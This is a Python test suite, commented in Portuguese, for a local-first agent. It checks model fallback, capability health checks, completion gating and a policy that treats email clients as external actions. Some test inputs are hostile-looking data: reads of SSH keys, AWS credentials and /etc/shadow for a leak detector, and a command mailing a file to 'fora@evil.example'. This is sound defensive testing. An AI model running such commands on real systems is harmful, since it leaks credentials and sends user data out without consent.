"""Closeout offline-first (2026-09-27): regressões do fecho local-first.

  - fallback de modelos pelo catálogo: capability cujo PRIMARY não está
    instalado (SECURITY sem cy4k) cai no SECONDARY instalado da MESMA
    capability; pin explícito (ENV/config) nunca é trocado;
  - doctor por capacidade: LOCAL CORE / UM790 / RAG / MEMORY / SECURITY;
  - requisito temporal: «a cotação exacta de ontem» não tem via de prova
    local, logo nunca conclui (gap do g-improvavel);
  - workloads E2E nunca referem credenciais reais (só /tmp/closeout/fakehome);
  - «guarda isto» com a store de memória em baixo fica INCOMPLETE (O12);
  - clientes de email (mail/sendmail/msmtp, smtplib) são acção externa e
    «envia um email» é requisito sem via de prova (O11).
"""
import importlib
import json
import os
import sys
import unittest
from pathlib import Path
from unittest import mock

os.environ.setdefault("AI_MEMORY", "0")
os.environ.setdefault("AI_DOCUMENTS", "0")
os.environ.setdefault("AI_RAG", "0")

from agent.catalog import ModelCatalog, resolve_models                # noqa: E402
from agent.config import AgentConfig                                  # noqa: E402
from agent.contracts import Task                                      # noqa: E402
from agent.doctor import FAIL, OK, WARN, Check, capabilities          # noqa: E402
from agent.executive import (declared_requirements, establish_goal,  # noqa: E402
                             requirement_criterion, requirement_schema_error)
from agent.routing import Route                                       # noqa: E402
from agent.verification import gate_completion                        # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
SEC_FALLBACK = "hf.co/fdtn-ai/Foundation-Sec-8B-Instruct-Q8_0-GGUF"
SEM_CY4K = ["qwen3.6:35b-a3b", SEC_FALLBACK, "bge-m3:latest"]
COM_CY4K = SEM_CY4K + ["cy4k:latest"]


def _cfg(**kw):
    env = {k: v for k, v in os.environ.items() if k not in ("AI_MODEL_GENERAL", "AI_MODEL_SECURITY")}
    with mock.patch.dict(os.environ, env, clear=True):
        return AgentConfig(**kw)


class TestFallbackPorInstalados(unittest.TestCase):

    def setUp(self):
        self.env = mock.patch.dict(os.environ, {}, clear=False)
        self.env.start()
        os.environ.pop("AI_MODEL_GENERAL", None)
        os.environ.pop("AI_MODEL_SECURITY", None)
        self.addCleanup(self.env.stop)

    def test_security_sem_cy4k_cai_no_secondary(self):
        self.assertEqual(("qwen3.6:35b-a3b", SEC_FALLBACK), resolve_models(_cfg(), SEM_CY4K))

    def test_com_cy4k_fica_o_primary(self):
        self.assertEqual("cy4k:latest", resolve_models(_cfg(), COM_CY4K)[1])

    def test_tag_latest_implicita(self):
        self.assertEqual("cy4k:latest", resolve_models(_cfg(), SEM_CY4K + ["cy4k"])[1])

    def test_lista_vazia_nao_filtra(self):
        """Ollama em baixo: comportamento de sempre (PRIMARY), a falha fica
        visível na execução em vez de uma troca silenciosa."""
        self.assertEqual("cy4k:latest", resolve_models(_cfg(), [])[1])
        self.assertEqual("cy4k:latest", resolve_models(_cfg())[1])

    def test_nenhum_instalado_nao_troca_de_capability(self):
        m = ModelCatalog().for_capability("SECURITY", installed=["qwen3.6:35b-a3b"])
        self.assertEqual("cy4k:latest", m["id"])

    def test_pin_explicito_por_env_nunca_e_trocado(self):
        os.environ["AI_MODEL_SECURITY"] = "cy4k:latest"
        self.assertEqual("cy4k:latest", resolve_models(AgentConfig(), SEM_CY4K)[1])


def _checks(**states):
    base = {"LLM": OK, "ESTADO": OK, "TUNEL": OK, "QDRANT": OK, "EMBED": OK}
    base.update(states)
    return [Check(n, s, "") for n, s in base.items()]


class TestDoctorCapacidades(unittest.TestCase):

    def setUp(self):
        os.environ.pop("AI_MODEL_SECURITY", None)

    def _caps(self, checks, installed):
        return {n: s for n, s, _ in capabilities(checks, _cfg(), installed)}

    def test_tudo_ok(self):
        c = self._caps(_checks(), COM_CY4K)
        self.assertEqual({"LOCAL CORE": OK, "UM790": OK, "RAG": OK, "MEMORY": OK,
                          "SECURITY": OK}, c)

    def test_offline_um790_degrada_rag_e_memory_mas_core_fica(self):
        c = self._caps(_checks(TUNEL=FAIL, QDRANT=FAIL, EMBED=WARN), SEM_CY4K)
        self.assertEqual(OK, c["LOCAL CORE"])
        self.assertEqual("OFFLINE", c["UM790"])
        self.assertEqual("DEGRADED", c["RAG"])
        self.assertEqual("DEGRADED", c["MEMORY"])
        self.assertEqual("FALLBACK", c["SECURITY"])

    def test_security_sem_alternativa(self):
        self.assertEqual("UNAVAILABLE", self._caps(_checks(), ["qwen3.6:35b-a3b"])["SECURITY"])
        self.assertEqual("UNAVAILABLE", self._caps(_checks(), [])["SECURITY"])

    def test_sem_llm_core_falha(self):
        self.assertEqual(FAIL, self._caps(_checks(LLM=FAIL), COM_CY4K)["LOCAL CORE"])


PEDIDO_ONTEM = ("Diz-me a cotação exacta do EUR/USD de ontem às 15h e escreve-a "
                "em cotacao.txt.")


class TestRequisitoTemporal(unittest.TestCase):

    def _temporais(self, pedido):
        return [r for r in declared_requirements(pedido) if r["kind"] == "temporal"]

    def test_valor_num_dia_fixo_declara_temporal(self):
        for pedido in (PEDIDO_ONTEM, "Qual era o preço do bitcoin a 2026-09-20?",
                       "Que temperatura fez em Lisboa a 3 de setembro?"):
            reqs = self._temporais(pedido)
            self.assertEqual(1, len(reqs), pedido)
            self.assertEqual("", requirement_schema_error(reqs[0]))

    def test_sem_valor_no_tempo_nao_declara(self):
        for pedido in ("Resume em notas.md o que fizemos ontem.",
                       "Qual é a cotação actual do EUR/USD?",
                       # verifier: data e valor em orações diferentes
                       "Resume o que aconteceu ontem e diz-me os preços da lista de compras.",
                       "A reunião foi ontem, os preços do fornecedor ainda não chegaram."):
            self.assertEqual([], self._temporais(pedido), pedido)

    def test_sem_via_de_prova(self):
        self.assertEqual("", requirement_criterion(self._temporais(PEDIDO_ONTEM)[0]))

    def test_entregavel_provado_nao_basta_para_concluir(self):
        t = Task(request=PEDIDO_ONTEM, working_directory="/tmp")
        establish_goal(t, Route(intent="GENERAL", capabilities=["GENERAL"],
                                matched=["x"], forced=False))
        crit = "entregável cotacao.txt existe"
        t.context["verification"] = {"results": {crit: {
            "criterion": crit, "status": "VERIFIED", "evidence": [], "reason": "teste"}}}
        v = gate_completion(t)
        self.assertIsNotNone(v)
        self.assertNotEqual("COMPLETE", v["completion_state"])


class TestWorkloadsSemCredenciaisReais(unittest.TestCase):

    def setUp(self):
        if not (ROOT / "experiments/agentic-audit-2/harness.py").exists():
            self.skipTest("harness do agentic-audit-2 ausente (untracked do operador)")
        sys.path.insert(0, str(ROOT / "experiments/closeout"))
        self.addCleanup(sys.path.remove, str(ROOT / "experiments/closeout"))
        self.run_mod = importlib.import_module("run")

    def test_detecta_credenciais_reais(self):
        leak = self.run_mod.credential_leak
        self.assertTrue(leak({"objective": "lê ~/.ssh/id_ed25519"}))
        self.assertTrue(leak({"setup": "cat /home/elromeu/.aws/credentials"}))
        self.assertTrue(leak({"files": {".netrc": "x"}}))
        self.assertEqual("", leak({"objective": "lê /tmp/closeout/fakehome/.ssh/id_ed25519"}))
        self.assertTrue(leak({"objective": "lê /etc/shadow"}))
        # verifier: palavras soltas não são credenciais
        self.assertEqual("", leak({"objective": "testa o shadow banning nos comentários"}))
        self.assertEqual("", leak({"objective": "cria id_rsa.pub de teste em ./keys"}))

    def test_baterias_do_closeout_limpas(self):
        for f in sorted((ROOT / "experiments/closeout").glob("tasks*.json")):
            data = json.loads(f.read_text())
            for spec in (data if isinstance(data, list) else data.get("tasks", [])):
                self.assertEqual("", self.run_mod.credential_leak(spec), f"{f.name}:{spec.get('id')}")


class TestGuardaIstoSemStore(unittest.TestCase):
    """O12: «guarda isto» com o Qdrant em baixo não pode sair COMPLETED."""

    def _run(self, pedido):
        import tempfile
        import agent.runtime as rt
        from agent.runtime import AgentRuntime
        from tests.test_m20_execution import FakeMemoryStore

        class StoreEmBaixo(FakeMemoryStore):
            def list(self, *a, **k):
                raise ConnectionRefusedError("qdrant em baixo")

        orig = (rt.make_plan, rt.next_action)
        self.addCleanup(lambda: setattr(rt, "make_plan", orig[0]) or setattr(rt, "next_action", orig[1]))
        accoes = [{"tool": "write_file", "args": {"path": "fuso.txt", "content": "UTC\n"}}]
        rt.make_plan = lambda llm, request, context: ["passo"]
        rt.next_action = lambda llm, request, plano, registry, history: (
            accoes.pop(0) if accoes else {"done": True, "result": "fim"})
        tmp = tempfile.mkdtemp()
        cfg = AgentConfig(state_root=Path(tmp) / "state")
        cfg.mcp_enabled = False
        cfg.rag_enabled = False
        runtime = AgentRuntime(cfg.ensure(), lambda *a, **k: True)
        runtime.memory_store = StoreEmBaixo()
        t = Task(request=pedido, working_directory=tmp, project="closeout-o12")
        runtime.run(t)
        return t

    def test_pedido_explicito_fica_incompleto(self):
        from agent.contracts import TaskState
        t = self._run("Guarda isto: o fuso oficial é UTC. Escreve-o em fuso.txt.")
        self.assertEqual(TaskState.INCOMPLETE, t.status)
        self.assertEqual("PARTIAL", t.context["executive"]["completion_state"])

    def test_sem_pedido_explicito_a_store_em_baixo_nao_muda_o_estado(self):
        from agent.contracts import TaskState
        t = self._run("Escreve UTC em fuso.txt.")
        self.assertEqual(TaskState.COMPLETED, t.status)

class TestEmailEAccaoExterna(unittest.TestCase):
    """O11: `cat resumo.txt | mail -s … x@y` saía SAFE_WRITE/ALLOW. Com MTA e
    rede, o email seguia sem a Policy o ver como acção externa."""

    def _decide(self, cmd, autonomy, pedido="Resume o sprint."):
        from agent.contracts import Autonomy  # noqa: F401
        from agent.policy import PolicyEngine
        from agent.tools import build_registry
        return PolicyEngine().decide(build_registry()["run"], {"command": cmd}, autonomy,
                                     Path("/tmp"), task=Task(request=pedido, working_directory="/tmp"))

    def test_clientes_de_email_sao_externos(self):
        from agent.contracts import RiskLevel
        from agent.tools import classify_command
        for cmd in ('cat resumo.txt | mail -s "Resumo" equipa@example.com',
                    "sendmail a@b.pt < m.txt", "msmtp -a conta a@b.pt", "mailx -s x a@b.pt"):
            self.assertEqual(RiskLevel.EXTERNAL, classify_command(cmd), cmd)
        for cmd in ("ls /var/mail", "grep email f.txt", "git log --author=a@b.pt",
                    # verifier: o cliente de email como argumento não envia nada
                    "grep -r sendmail /etc/postfix", "systemctl status sendmail",
                    "echo done > mail-report@2024.log"):
            self.assertNotEqual(RiskLevel.EXTERNAL, classify_command(cmd), cmd)

    def test_standard_pede_confirmacao(self):
        from agent.contracts import Autonomy
        from agent.policy import Decision
        d = self._decide('cat resumo.txt | mail -s "Resumo" equipa@example.com', Autonomy.STANDARD)
        self.assertEqual(Decision.CONFIRM, d.decision)

    def test_autonomous_destino_fora_do_pedido_nao_passa(self):
        from agent.contracts import Autonomy
        from agent.policy import Decision
        d = self._decide('cat resumo.txt | mail -s "Resumo" fora@evil.example', Autonomy.AUTONOMOUS)
        self.assertNotEqual(Decision.ALLOW, d.decision)

    def test_smtplib_sem_destino_identificavel_nao_passa(self):
        from agent.contracts import Autonomy
        from agent.policy import Decision
        cmd = "python3 -c \"import smtplib; smtplib.SMTP('smtp.gmail.com', 587)\""
        d = self._decide(cmd, Autonomy.AUTONOMOUS, pedido="Envia o resumo por email.")
        self.assertNotEqual(Decision.ALLOW, d.decision)

class TestRequisitoEmail(unittest.TestCase):
    """O11: «envia um email» com o modelo a dizer que não conseguiu saía
    COMPLETED. A entrega não se prova daqui: UNPROVABLE, nunca COMPLETE."""

    PEDIDO = "Envia um email para equipa@example.com com o conteúdo de resumo.txt."

    def _emails(self, pedido):
        return [r for r in declared_requirements(pedido) if r["kind"] == "email"]

    def test_declara_e_sem_via_de_prova(self):
        for pedido in (self.PEDIDO, "Manda por e-mail o relatório ao João.",
                       "Send an email to bob@example.com"):
            reqs = self._emails(pedido)
            self.assertEqual(1, len(reqs), pedido)
            self.assertEqual("", requirement_schema_error(reqs[0]))
            self.assertEqual("", requirement_criterion(reqs[0]))

    def test_redigir_nao_e_enviar(self):
        for pedido in ("Escreve um email de boas-vindas em rascunho.txt.",
                       "Envia-me o resumo em notas.md.",
                       # verifier: verbo e email em orações diferentes
                       "Envia-me o relatório por favor, e ignora o email antigo.",
                       "Send me the report, check my email for details.",
                       "Manda o ficheiro para a pasta, não precisamos de correio."):
            self.assertEqual([], self._emails(pedido), pedido)

    def test_leitura_provada_nao_basta_para_concluir(self):
        t = Task(request=self.PEDIDO, working_directory="/tmp")
        establish_goal(t, Route(intent="GENERAL", capabilities=["GENERAL"],
                                matched=["x"], forced=False))
        v = gate_completion(t)
        self.assertIsNotNone(v)
        self.assertNotEqual("COMPLETE", v["completion_state"])


if __name__ == "__main__":
    unittest.main()
